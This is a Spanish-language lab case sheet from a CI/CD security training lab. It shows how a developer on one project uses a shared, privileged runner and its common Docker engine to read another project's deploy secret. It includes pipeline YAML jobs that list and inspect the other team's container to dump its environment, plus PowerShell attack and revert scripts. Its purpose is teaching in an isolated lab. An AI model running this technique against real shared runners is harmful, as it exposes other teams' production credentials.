# CP-05 (CICD-SEC-5: controles de acceso del pipeline insuficientes)

**Configuración vulnerable (estado inicial):** el runner R3 es **compartido** entre `app-p3` y `app-objetivo` y corre en modo **privilegiado** sobre un motor `dind` aislado (estado base). El secreto objetivo, del proyecto `app-objetivo`, es `PROD_DEPLOY_KEY_CP05` (`TESTIGO-CP05-e1a7c3b9`).

## Ataque

Lo lanza el perfil **P3** (`p3-otro`, Developer en `app-p3`), con su contraseña (`LAB_P3_PASSWORD`), nunca como root. R3 es un **único runner privilegiado** compartido por `app-objetivo` y `app-p3` sobre un **motor Docker común**. En dos fases:

- **Fase A (objetivo, P1):** `app-objetivo`, al usar R3, deja en el motor compartido un contenedor de despliegue con su secreto `PROD_DEPLOY_KEY_CP05` en el entorno.
- **Fase B (P3):** un trabajo de P3 en el mismo R3 privilegiado alcanza ese motor, lista los contenedores del otro equipo, inspecciona el del objetivo y recupera su secreto.

**Criterio de éxito:** P3 recupera `TESTIGO-CP05-e1a7c3b9`, de otro proyecto, a través del motor compartido.

**Antes de atacar, prepara el laboratorio una vez** (precarga el cliente Docker en el motor de R3; el lab no tiene salida a Internet):

```powershell
powershell -ExecutionPolicy Bypass -File casos\cp-05\ataque\Preparar.ps1
```

### Automático

```powershell
powershell -ExecutionPolicy Bypass -File casos\cp-05\ataque\Atacar.ps1
```

Escribe un informe en `cp-05\resultados\`. Re-ejecutable: contra el estado mitigado (runner no privilegiado o no compartido) P3 no alcanza el contenedor del objetivo.

### Reproducción manual

El vector usa que ambos equipos comparten un motor Docker privilegiado. Se ve con dos trabajos en la etiqueta `shared` (runner R3), ambos con `DOCKER_HOST` apuntando al motor común:

1. Como `p1-dev`, en una rama de `app-objetivo`, un trabajo `shared` deja un contenedor con el secreto:
   ```yaml
   prep-objetivo:
     tags: [shared]
     image: { name: docker:29.9.1-dind, entrypoint: [""] }
     variables: { DOCKER_HOST: 'tcp://172.17.0.1:2375' }
     script: [ 'docker run -d --name cp05-obj-deploy -e PROD_DEPLOY_KEY_CP05 alpine:3.21 sleep 3600' ]
   ```
2. Como `p3-otro`, en una rama de `app-p3`, otro trabajo `shared` inspecciona ese contenedor:
   ```yaml
   exfil-cp05:
     tags: [shared]
     image: { name: docker:29.9.1-dind, entrypoint: [""] }
     variables: { DOCKER_HOST: 'tcp://172.17.0.1:2375' }
     script:
       - docker ps
       - docker inspect cp05-obj-deploy --format '{{range .Config.Env}}{{println .}}{{end}}'
   ```
3. En el registro del trabajo de P3 aparece `PROD_DEPLOY_KEY_CP05=TESTIGO-CP05-e1a7c3b9`: un equipo leyó el secreto de otro a través del runner compartido.

Nota: el «anfitrión» es el servicio `dind` del laboratorio (red interna, sin salida a Internet), nunca tu máquina.

### Volver al estado inicial

```powershell
powershell -ExecutionPolicy Bypass -File casos\cp-05\ataque\Revertir-Ataque.ps1
```

Elimina el contenedor dejado en el motor, las ramas de ataque y sus pipelines.

## Mitigación

Pendiente (`mitigado/` vacía). En resumen: no compartir un runner privilegiado entre proyectos, quitar `privileged` y aislar runners por proyecto; se desarrollará en la fase de contramedidas.
